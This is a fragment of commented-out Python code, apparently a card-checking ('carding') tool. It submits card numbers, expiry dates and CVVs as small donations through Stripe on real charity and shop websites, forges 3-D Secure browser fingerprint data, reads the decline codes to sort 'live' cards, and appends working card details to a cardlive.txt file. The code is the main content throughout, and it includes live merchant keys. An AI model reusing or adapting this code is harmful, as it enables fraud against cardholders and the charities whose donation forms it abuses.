        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://careandrepair.org.uk',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://careandrepair.org.uk/give/default-donation-form?giveDonationFormInIframe=1',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'payment-mode': 'stripe',
        #     'form-id': '1063',
        # }

        # data = {
        #     'give-honeypot': '',
        #     'give-form-id-prefix': '1063-1',
        #     'give-form-id': '1063',
        #     'give-form-title': 'Default donation form',
        #     'give-current-url': 'https://careandrepair.org.uk/donate-online/',
        #     'give-form-url': 'https://careandrepair.org.uk/give/default-donation-form/',
        #     'give-form-minimum': '5.00',
        #     'give-form-maximum': '999999.99',
        #     'give-form-hash': hashhx,
        #     'give-price-id': 'custom',
        #     'give-recurring-logged-in-only': '',
        #     'give-logged-in-only': '1',
        #     '_give_is_donation_recurring': '0',
        #     'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
        #     'give-amount': '5.00',
        #     'give-recurring-period-donors-choice': 'month',
        #     'give_stripe_payment_method': idpm,
        #     'give_first': firstname,
        #     'give_last': lastname,
        #     'give_email': email,
        #     'payment-mode': 'stripe',
        #     'agency': 'Care & Repair Powys',
        #     'signup[]': 'Subscribe',
        #     'what_prompted_you_to_give_today': '',
        #     'card_name': fullname,
        #     'billing_country': 'US',
        #     'card_address': street,
        #     'card_address_2': '',
        #     'card_city': city,
        #     'card_state': state,
        #     'card_zip': zipcode,
        #     'give_gift_check_is_billing_address': 'yes',
        #     'give_gift_aid_address_option': 'billing_address',
        #     'give_gift_aid_card_first_name': '',
        #     'give_gift_aid_card_last_name': '',
        #     'give_gift_aid_billing_country': 'GB',
        #     'give_gift_aid_card_address': '',
        #     'give_gift_aid_card_address_2': '',
        #     'give_gift_aid_card_city': '',
        #     'give_gift_aid_card_state': '',
        #     'give_gift_aid_card_zip': '',
        #     'give_action': 'purchase',
        #     'give-gateway': 'stripe',
        #     'give_embed_form': '1',
        # }

        # response = see.post(
        #     'https://careandrepair.org.uk/give/default-donation-form/',
        #     params=params,
        #     headers=headers,
        #     data=data,
        # )
        # res = parse_response(response)
        # msg = res["error"]
        # pi = res["pi"]
        # client_secret = res["client_secret"]
        # acct = res["acct"]
        # pk_live = res["pk_live"]
        # payatt = res["payatt"]
        # if msg:
            
        #     if msg == "Your card's security code is incorrect.":
        #         safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}[APPROVED]{LWHITE}: {LGREEN}Card approved but incorrect CVC.{Style.RESET_ALL}")
        #         with file_lock:
        #             with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                 f.write(f"{cc}|{mm}|{yy}|{cvv}|APPROVED CCN\n")
        #         return True
            
        #     if msg == "Your card has insufficient funds.":
        #         safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}[APPROVED]{LWHITE}: {LGREEN}Card approved but insufficient funds.{Style.RESET_ALL}")
        #         with file_lock:
        #             with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                 f.write(f"{cc}|{mm}|{yy}|{cvv}|APPROVED INSUFFICIENT FUNDS\n")
        #         return True
            
        #     safe_print(f"  {cc}|{mm}|{yy}|{cvv} - {RED}[DECLINED]{WHITE}: {RED}{msg}{RESET}")
        #     return False
        
        # headers = {
        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://careandrepair.org.uk/',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'merchant': acct,
        #     'payment_intent': pi,
        #     'payment_intent_client_secret': client_secret,
        #     'publishable_key': pk_live,
        #     'source': payatt,
        #     'stripe_account': acct,
        # }

        # response = see.get('https://hooks.stripe.com/3d_secure_2/hosted', params=params, headers=headers)
        # resp = response.text
        # paymentClientId = gstr(resp, 'paymentIntentClientSecret" data-message="', '"')
        # pklive = gstr(resp, 'key" data-message="', '"')
        # stripeAccount = gstr(resp, 'stripeAccount" data-message="', '"')
        # stripeMerchant = gstr(resp, 'merchant" data-message="', '"')
        # Pi_Only = gstr(paymentClientId, 'pi_', '_secret')
        # pix = f"pi_{Pi_Only}"
        
        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'is_stripe_sdk': 'true',
        #     'client_secret': paymentClientId,
        #     'key': pklive,
        #     '_stripe_account': stripeAccount,
        # }

        # response = see.get(f'https://api.stripe.com/v1/payment_intents/{pix}', params=params, headers=headers)
        # response_data = response.json()
        # three_d_secure_2_source = response_data.get('next_action', {}).get('use_stripe_sdk', {}).get('three_d_secure_2_source')
        
        # headers = {
        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'dnt': '1',
        #     'origin': 'https://acs.sibs.pt',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://acs.sibs.pt/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     'threeDSMethodData': 'eyJ0aHJlZURTU2VydmVyVHJhbnNJRCI6IjA2MzBhNjJkLTMxYTAtNGNlMS1hOWE2LTI5N2FmNDI4ZTg0YSJ9',
        # }

        # response = see.post(
        #     f'https://hooks.stripe.com/3d_secure_2/fingerprint/{stripeAccount}/{three_d_secure_2_source}',
        #     headers=headers,
        #     data=data,
        # )
        
        # headers = {
        #     'accept': 'application/json',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     "source": three_d_secure_2_source,
        #     "browser": f'{{"fingerprintAttempted":true,"fingerprintData":"eyJ0aHJlZURTU2VydmVyVHJhbnNJRCI6IjA2MzBhNjJkLTMxYTAtNGNlMS1hOWE2LTI5N2FmNDI4ZTg0YSJ9","challengeWindowSize":"05","threeDSCompInd":"Y","browserJavaEnabled":false,"browserJavascriptEnabled":true,"browserLanguage":"en-US","browserColorDepth":"32","browserScreenHeight":"864","browserScreenWidth":"1536","browserTZ":"-420","browserUserAgent":"{UserAgent}"}}',
        #     "one_click_authn_device_support[hosted]": "true",
        #     "one_click_authn_device_support[same_origin_frame]": "false",
        #     "one_click_authn_device_support[spc_eligible]": "true",
        #     "one_click_authn_device_support[webauthn_eligible]": "false",
        #     "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
        #     "frontend_execution": "eyJmaW5nZXJwcmludE91dGNvbWUiOiJjYXB0dXJlZCIsImZpbmdlcnByaW50Q29tcGxldGVkQXQiOjE3NzgxNTg2NzE3MzcsImZpbmdlcnByaW50VGltZW91dCI6MTAsImZpbmdlcnByaW50U3RhcnRlZEF0IjoxNzc4MTU4NjY4NTI2fQ==",
        #     "key": pklive,
        #     "_stripe_account": stripeAccount
        # }

        # encoded_data = urlencode(data)

        # response = see.post('https://api.stripe.com/v1/3ds2/authenticate', headers=headers, data=encoded_data)
        
        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'is_stripe_sdk': 'false',
        #     'client_secret': paymentClientId,
        #     'key': pklive,
        #     '_stripe_account': stripeAccount,
        # }

        # response = see.get(f'https://api.stripe.com/v1/payment_intents/{pix}', params=params, headers=headers)
        # response_text = response.text
        # try:
        #     resp = json.loads(response_text)
        # except:
        #     resp = {}

        # err = resp.get("error") or {}
        # last = ((err.get("payment_intent") or {}).get("last_payment_error") or {})
        # status = gstr(response_text, '"status": "', '"')

        # decline_code = (
        #     last.get("decline_code")
        #     or last.get("code")
        #     or err.get("decline_code")
        #     or err.get("code")
        # )
        # message = last.get("message") or err.get("message")

        # if decline_code:
            
        #     if decline_code == "insufficient_funds" or message == "Your card has insufficient funds.":
        #         safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}[APPROVED]{LWHITE}: {LGREEN}Card approved but insufficient funds.{Style.RESET_ALL}")
        #         with file_lock:
        #             with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                 f.write(f"{cc}|{mm}|{yy}|{cvv}|APPROVED INSUFFICIENT FUNDS\n")
        #         return True
            
        #     if decline_code == "incorrect_cvc" or message == "Your card's security code is incorrect.":
        #         safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}[APPROVED]{LWHITE}: {LGREEN}Card approved but incorrect CVC.{Style.RESET_ALL}")
        #         with file_lock:
        #             with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                 f.write(f"{cc}|{mm}|{yy}|{cvv}|APPROVED CCN\n")
        #         return True
            
        #     safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}{decline_code.upper()}{LWHITE}: {LRED}{message}{Style.RESET_ALL}")
        #     return False

        # if status == "succeeded":
        #     safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}[APPROVED]{LWHITE}: {LGREEN}Card charged.{Style.RESET_ALL}")
        #     with file_lock:
        #         with open("cardlive.txt", "a", encoding="utf-8") as f:
        #             f.write(f"{cc}|{mm}|{yy}|{cvv}|CHARGED\n")
        #     return True
        
        # if status == "requires_payment_method" or status == "requires_action":
        #     safe_print(f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LYELLOW}[THREE3DS]{LWHITE}: {LYELLOW}Further verification required.{Style.RESET_ALL}")
        #     return False
        
        # safe_print(response.text)

# ---------------- BATAS -------------------------
  
        
        # safe_print(response.text)
        # with file_lock:
        #     with open("3ds.txt", "a", encoding="utf-8") as f:
        #         f.write(f"{cc}|{mm}|{yy}|{cvv}\n\n{response.text}\n{'='*60}\n")
        # return True

        # headers = {
        #     'accept': 'application/json',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # data = f'use_stripe_sdk=true&mandate_data[customer_acceptance][type]=online&mandate_data[customer_acceptance][online][infer_from_client]=true&key={pk_live}&_stripe_version=2024-06-20&client_secret={client_secret}'

        # response = see.post(
        #     f'https://api.stripe.com/v1/payment_intents/{pi}/confirm',
        #     headers=headers,
        #     data=data,
        # )
        # response_data = response.json()
        # safe_print(response.text)
        # three_d_secure_2_source = response_data.get('next_action', {}).get('use_stripe_sdk', {}).get('three_d_secure_2_source')

        # headers = {
        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://geoissuer.cardinalcommerce.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://geoissuer.cardinalcommerce.com/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     'threeDSMethodData': 'eyJ0aHJlZURTU2VydmVyVHJhbnNJRCI6ImMxMmU5NmRhLWY0OWUtNDc1Yi05NzMyLTZkYWNjOTJkZTdhMCJ9',
        # }

        # response = see.post(
        #     f'https://hooks.stripe.com/3d_secure_2/fingerprint/{acct}/{three_d_secure_2_source}',
        #     headers=headers,
        #     data=data,
        # )

        # headers = {
        #     'accept': 'application/json',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # browser_data = {
        #     "fingerprintAttempted": True,
        #     "challengeWindowSize": None,
        #     "threeDSCompInd": "Y",
        #     "browserJavaEnabled": False,
        #     "browserJavascriptEnabled": True,
        #     "browserLanguage": "en-GB",
        #     "browserColorDepth": "24",
        #     "browserScreenHeight": "1080",
        #     "browserScreenWidth": "1920",
        #     "browserTZ": "0",
        #     "browserUserAgent": UserAgent
        # }

        # browser_json = json.dumps(browser_data)
        # browser_encoded = quote_plus(browser_json)

        # data = (
        #     f'source={three_d_secure_2_source}&'
        #     f'browser={browser_encoded}&'
        #     f'one_click_authn_device_support[hosted]=false&'
        #     f'one_click_authn_device_support[same_origin_frame]=false&'
        #     f'one_click_authn_device_support[spc_eligible]=false&'
        #     f'one_click_authn_device_support[webauthn_eligible]=false&'
        #     f'one_click_authn_device_support[publickey_credentials_get_allowed]=true&'
        #     f'key={pk_live}&'
        #     f'_stripe_version=2024-06-20'
        # )

        # response = see.post('https://api.stripe.com/v1/3ds2/authenticate', headers=headers, data=data)

        # headers = {
        #     'accept': 'application/json',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'is_stripe_sdk': 'false',
        #     'client_secret': client_secret,
        #     'key': pk_live,
        #     '_stripe_version': '2024-06-20',
        # }

        # response = see.get(f'https://api.stripe.com/v1/payment_intents/{pi}', params=params, headers=headers)
        # response_text = response.text

        

        # ips = see.get("https://api64.ipify.org?format=json").json().get("ip")

        # headers = {
        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'accept-language': 'en-US,en;q=0.9',
        #     'cache-control': 'no-cache',
        #     'origin': 'https://therecursive.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://therecursive.com/shop/donations/one-time-donation/',
        #     'user-agent': UserAgent
        # }

        # payload = {
        #     'nyp': (None, '1,00'),
        #     'update-price': (None, ''),
        #     '_nypnonce': (None, ''),
        #     'quantity': (None, '1'),
        #     'add-to-cart': (None, '204'),
        # }

        # response = see.post(
        #     'https://therecursive.com/shop/donations/one-time-donation/',
        #     headers=headers,
        #     data=payload,
        #     verify=False,
        #     timeout=20
        # )

        # headers = {
        #     'Host': 'therecursive.com',
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Referer': 'https://therecursive.com/shop/donations/one-time-donation/',
        #     'User-Agent': UserAgent,
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        # }

        # response = see.get('https://therecursive.com/basket/', headers=headers, timeout=20)
        # resp = response.text
        # x_wpnonce = gstr(resp, 'wp.apiFetch.createNonceMiddleware( "', '"')


        # headers = {
        #     'accept': 'application/json, */*;q=0.1',
        #     'accept-language': 'en-US,en;q=0.9',
        #     'cache-control': 'no-cache',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://therecursive.com/basket/',
        #     'user-agent': UserAgent,
        #     'x-wp-nonce': x_wpnonce,
        # }

        # params = {
        #     '_locale': 'user',
        # }

        # response = see.get('https://therecursive.com/wp-json/wc/store/v1/cart', params=params, headers=headers, timeout=20)

        # headers = {
        #     'Host': 'therecursive.com',
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Referer': 'https://therecursive.com/basket/',
        #     'User-Agent': UserAgent,
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        # }

        # response = see.get('https://therecursive.com/checkout/', headers=headers, timeout=20)
        # respx = response.text
        # wooProcecNonce = gstr(respx, 'woocommerce-process-checkout-nonce" value="', '"')
        # securityNonce = gstr(respx, 'update_order_review_nonce":"', '"')


        # headers = {
        #     'Host': 'therecursive.com',
        #     'X-Requested-With': 'XMLHttpRequest',
        #     'User-Agent': UserAgent,
        #     'Accept': '*/*',
        #     'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        #     'Origin': 'https://therecursive.com',
        #     'Referer': 'https://therecursive.com/checkout/',
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        # }

        # params = {
        #     'wc-ajax': 'update_order_review',
        # }

        # post_data_dict = {
        #     "wc_order_attribution_session_entry": "https://therecursive.com/shop/donations/one-time-donation/",
        #     "wc_order_attribution_session_start_time": today1,
        #     "billing_email": email,
        #     "billing_address_1": street,
        # }

        # data = {
        #     "security": securityNonce,
        #     "payment_method": "stripe",
        #     "country": "US",
        #     "state": state,
        #     "postcode": zipcode,
        #     "city": city,
        #     "address": street,
        #     "address_2": "",
        #     "s_country": "US",
        #     "s_state": state,
        #     "s_postcode": zipcode,
        #     "s_city": city,
        #     "s_address": street,
        #     "s_address_2": "",
        #     "has_full_address": "true",
        #     "post_data": urlencode(post_data_dict)
        # }

        # response = see.post('https://therecursive.com/', params=params, headers=headers, data=data, timeout=20)

        # headers = {
        #     'Host': 'api.stripe.com',
        #     'User-Agent': UserAgent,
        #     'Accept': 'application/json',
        #     'Content-Type': 'application/x-www-form-urlencoded',
        #     'Origin': 'https://js.stripe.com',
        #     'Referer': 'https://js.stripe.com/',
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        #     'Connection': 'keep-alive',
        # }

        # response = see.get(
        #     f'https://api.stripe.com/v1/elements/sessions?deferred_intent[mode]=payment&deferred_intent[amount]=100&deferred_intent[currency]=eur&deferred_intent[payment_method_types][0]=card&deferred_intent[payment_method_types][1]=link&currency=eur&key=pk_live_51ODisrGBTPf2yoVpPxcEgVB6X6usKuR7OEbTeTKv2wFZrwiUA3pgtj7xCFfm5U1l0ubrvyXQv9kVgxbQRAH3IHb700XmBPjxVf&_stripe_version=2025-09-30.clover&elements_init_source=stripe.elements&referrer_host=therecursive.com&stripe_js_id={str(uuid.uuid4())}&locale=en-GB&type=deferred_intent',
        #     headers=headers,
        #     verify=False,
        #     timeout=20
        # )

        # headers = {
        #     'Host': 'api.stripe.com',
        #     'User-Agent': UserAgent,
        #     'Accept': 'application/json',
        #     'Content-Type': 'application/x-www-form-urlencoded',
        #     'Origin': 'https://js.stripe.com',
        #     'Referer': 'https://js.stripe.com/',
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        #     'Connection': 'keep-alive',
        # }

        # data = {
        #     "billing_details[name]": fullname,
        #     "billing_details[email]": email,
        #     "billing_details[phone]": phoneNumber,
        #     "billing_details[address][city]": city,
        #     "billing_details[address][country]": "US",
        #     "billing_details[address][line1]": street,
        #     "billing_details[address][line2]": "",
        #     "billing_details[address][postal_code]": zipcode,
        #     "billing_details[address][state]": state,
        #     "type": "card",
        #     "card[number]": cc,
        #     "card[cvc]": cvv,
        #     "card[exp_year]": yy,
        #     "card[exp_month]": mm,
        #     "allow_redisplay": "unspecified",
        #     "pasted_fields": "number,cvc",
        #     "payment_user_agent": "stripe.js/58c31ec645; stripe-js-v3/58c31ec645; payment-element; deferred-intent",
        #     "referrer": "https://therecursive.com",
        #     "time_on_page": "1792637",
        #     "client_attribution_metadata[client_session_id]": "067a60a6-1646-47ec-90a7-69f06fee26af",
        #     "client_attribution_metadata[merchant_integration_source]": "elements",
        #     "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        #     "client_attribution_metadata[merchant_integration_version]": "2021",
        #     "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
        #     "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
        #     "client_attribution_metadata[elements_session_id]": "elements_session_1hHtKrGTgjG",
        #     "client_attribution_metadata[elements_session_config_id]": "caf5e025-5ca5-4ec6-abd1-d588b2cc21dc",
        #     "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
        #     "guid": str(uuid.uuid4()),
        #     "muid": str(uuid.uuid4()),
        #     "sid": str(uuid.uuid4()),
        #     "key": "pk_live_51ODisrGBTPf2yoVpPxcEgVB6X6usKuR7OEbTeTKv2wFZrwiUA3pgtj7xCFfm5U1l0ubrvyXQv9kVgxbQRAH3IHb700XmBPjxVf",
        #     "_stripe_version": "2025-09-30.clover",
        # }

        # response = see.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=20)
        # data = response.json()
        # err = data.get("error", {})
        # message = err.get("message") or err.get("code")
        # pm_id = data.get("id")

        # if message:
        #     safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}DECLINED{LWHITE}: {LRED}{message}{Style.RESET_ALL}")
        #     return False

        # headers = {
        #     'Host': 'therecursive.com',
        #     'X-Requested-With': 'XMLHttpRequest',
        #     'User-Agent': UserAgent,
        #     'Accept': 'application/json, text/javascript, */*; q=0.01',
        #     'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        #     'Origin': 'https://therecursive.com',
        #     'Referer': 'https://therecursive.com/checkout/',
        #     'Accept-Language': 'en-US,en;q=0.9',
        #     'Priority': 'u=1, i',
        #     'Connection': 'keep-alive',
        # }

        # params = {
        #     'wc-ajax': 'checkout',
        # }

        # data = f'wc_order_attribution_source_type=typein&wc_order_attribution_referrer=(none)&wc_order_attribution_utm_campaign=(none)&wc_order_attribution_utm_source=(direct)&wc_order_attribution_utm_medium=(none)&wc_order_attribution_utm_content=(none)&wc_order_attribution_utm_id=(none)&wc_order_attribution_utm_term=(none)&wc_order_attribution_utm_source_platform=(none)&wc_order_attribution_utm_creative_format=(none)&wc_order_attribution_utm_marketing_tactic=(none)&wc_order_attribution_session_entry=https%3A%2F%2Ftherecursive.com%2Fshop%2Fdonations%2Fone-time-donation%2F&wc_order_attribution_session_start_time={today1}&wc_order_attribution_session_pages=5&wc_order_attribution_session_count=1&wc_order_attribution_user_agent={UserAgent}&billing_email={email}&billing_first_name={firstname}&billing_last_name={lastname}&billing_company=&billing_country=US&billing_address_1={street}&billing_address_2=&billing_city={city}&billing_state={state}&billing_postcode={zipcode}&billing_phone={phoneNumber}&order_comments=&payment_method=stripe&wc-stripe-payment-method-upe=&wc_stripe_selected_upe_payment_type=&woocommerce-process-checkout-nonce={wooProcecNonce}&_wp_http_referer=%2F%3Fwc-ajax%3Dupdate_order_review&wc-stripe-payment-method={pm_id}'

        # response = see.post('https://therecursive.com/', params=params, headers=headers, data=data, timeout=35)
        # data = response.json()
        # result = data.get("result")

        # redirect = data.get("redirect", "")
        # payment_method = data.get("payment_method")

        # m = re.search(r"<li>\s*(.*?)\s*</li>", data.get("messages", ""))
        # message = (m.group(1).split(":", 1)[-1].strip() if m else None)

        # if result == "success" and payment_method:

        #     if "wc-stripe-confirm-pi" in redirect:
        #         parts = redirect.split(":") if "wc-stripe-confirm-pi" in redirect else []
        #         pi_secret = parts[2] if len(parts) > 2 else None
        #         pi = pi_secret.split("_secret_")[0] if pi_secret and "_secret_" in pi_secret else None

        #         headers = {
        #             'accept': 'application/json',
        #             'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #             'cache-control': 'no-cache',
        #             'content-type': 'application/x-www-form-urlencoded',
        #             'origin': 'https://js.stripe.com',
        #             'pragma': 'no-cache',
        #             'priority': 'u=1, i',
        #             'referer': 'https://js.stripe.com/',
        #             'user-agent': UserAgent,
        #         }

        #         data = f'use_stripe_sdk=true&mandate_data[customer_acceptance][type]=online&mandate_data[customer_acceptance][online][infer_from_client]=true&key=pk_live_51ODisrGBTPf2yoVpPxcEgVB6X6usKuR7OEbTeTKv2wFZrwiUA3pgtj7xCFfm5U1l0ubrvyXQv9kVgxbQRAH3IHb700XmBPjxVf&_stripe_version=2025-09-30.clover&client_attribution_metadata[client_session_id]=6e015307-2407-4cef-811e-e7830843b485&client_attribution_metadata[merchant_integration_source]=l1&client_secret={pi_secret}'

        #         response = see.post(
        #             f'https://api.stripe.com/v1/payment_intents/{pi}/confirm',
        #             headers=headers,
        #             data=data,
        #             timeout=30
        #         )
        #         response_text = response.text
        #         try:
        #             resp = json.loads(response_text)
        #         except:
        #             resp = {}

        #         err = resp.get("error") or {}
        #         last = ((err.get("payment_intent") or {}).get("last_payment_error") or {})
        #         status = gstr(response_text, '"status": "', '"')

        #         decline_code = (
        #             last.get("decline_code")
        #             or last.get("code")
        #             or err.get("decline_code")
        #             or err.get("code")
        #         )
        #         message = last.get("message") or err.get("message")

        #         if decline_code:
        #             safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}{decline_code.upper()}{LWHITE}: {LRED}{message}{Style.RESET_ALL}")
        #             return False

        #         if status == "succeeded":
        #             safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}APPROVED{LWHITE}: {LGREEN}Card charged.{Style.RESET_ALL}")
        #             with file_lock:
        #                 with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                     f.write(f"{cc}|{mm}|{yy}|{cvv}|CHARGED\n")
        #             return True

        #         if status == "requires_action":
        #             data = response.json()
        #             sdk = data.get("next_action", {}).get("use_stripe_sdk", {})
        #             merchant = sdk.get("merchant")
        #             server_transaction_id = sdk.get("server_transaction_id")
        #             three_d_secure_2_source = sdk.get("three_d_secure_2_source")

        #             payload = {
        #                 "threeDSServerTransID": server_transaction_id
        #             }

        #             encoded = base64.b64encode(json.dumps(payload).encode()).decode()

        #             headers = {
        #                 'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #                 'cache-control': 'no-cache',
        #                 'content-type': 'application/x-www-form-urlencoded',
        #                 'origin': 'https://geoissuer.cardinalcommerce.com',
        #                 'pragma': 'no-cache',
        #                 'priority': 'u=0, i',
        #                 'referer': 'https://geoissuer.cardinalcommerce.com/',
        #                 'user-agent': UserAgent,
        #             }

        #             data = {
        #                 'threeDSMethodData': encoded,
        #             }

        #             see.post(
        #                 f'https://hooks.stripe.com/3d_secure_2/fingerprint/{merchant}/{three_d_secure_2_source}',
        #                 headers={
        #                     "User-Agent": UserAgent,
        #                     "Content-Type": "application/x-www-form-urlencoded"
        #                 },
        #                 data=f"source={three_d_secure_2_source}",
        #                 timeout=20
        #             )

        #             # --- BUILD FINGERPRINT DATA ---
        #             fingerprint_payload = {
        #                 "threeDSServerTransID": server_transaction_id
        #             }

        #             fingerprintData = base64.b64encode(
        #                 json.dumps(fingerprint_payload, separators=(",", ":")).encode()
        #             ).decode()

        #             # --- BROWSER OBJECT ---
        #             browser = {
        #                 "fingerprintAttempted": True,
        #                 "fingerprintData": fingerprintData,
        #                 "challengeWindowSize": None,
        #                 "threeDSCompInd": "Y",
        #                 "browserJavaEnabled": False,
        #                 "browserJavascriptEnabled": True,
        #                 "browserLanguage": "en-US",
        #                 "browserColorDepth": "32",
        #                 "browserScreenHeight": "864",
        #                 "browserScreenWidth": "1536",
        #                 "browserTZ": "-420",
        #                 "browserUserAgent": UserAgent
        #             }

        #             browser_json = json.dumps(browser, separators=(",", ":"))

        #             # --- AUTH PAYLOAD ---
        #             payload = {
        #                 "source": three_d_secure_2_source,
        #                 "browser": browser_json,
        #                 "one_click_authn_device_support[hosted]": "false",
        #                 "one_click_authn_device_support[same_origin_frame]": "false",
        #                 "one_click_authn_device_support[spc_eligible]": "true",
        #                 "one_click_authn_device_support[webauthn_eligible]": "false",
        #                 "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
        #                 "key": "pk_live_51ODisrGBTPf2yoVpPxcEgVB6X6usKuR7OEbTeTKv2wFZrwiUA3pgtj7xCFfm5U1l0ubrvyXQv9kVgxbQRAH3IHb700XmBPjxVf",
        #                 "_stripe_version": "2025-09-30.clover"
        #             }

        #             data_encoded = urlencode(payload)

        #             # --- AUTHENTICATE ---
        #             r = see.post(
        #                 "https://api.stripe.com/v1/3ds2/authenticate",
        #                 headers={
        #                     "Content-Type": "application/x-www-form-urlencoded",
        #                     "User-Agent": UserAgent
        #                 },
        #                 data=data_encoded,
        #                 timeout=25
        #             )


        #             headers = {
        #                 'accept': 'application/json',
        #                 'cache-control': 'no-cache',
        #                 'content-type': 'application/x-www-form-urlencoded',
        #                 'origin': 'https://js.stripe.com',
        #                 'pragma': 'no-cache',
        #                 'priority': 'u=1, i',
        #                 'referer': 'https://js.stripe.com/',
        #                 'user-agent': UserAgent,
        #             }

        #             params = {
        #                 'is_stripe_sdk': 'false',
        #                 'client_secret': pi_secret,
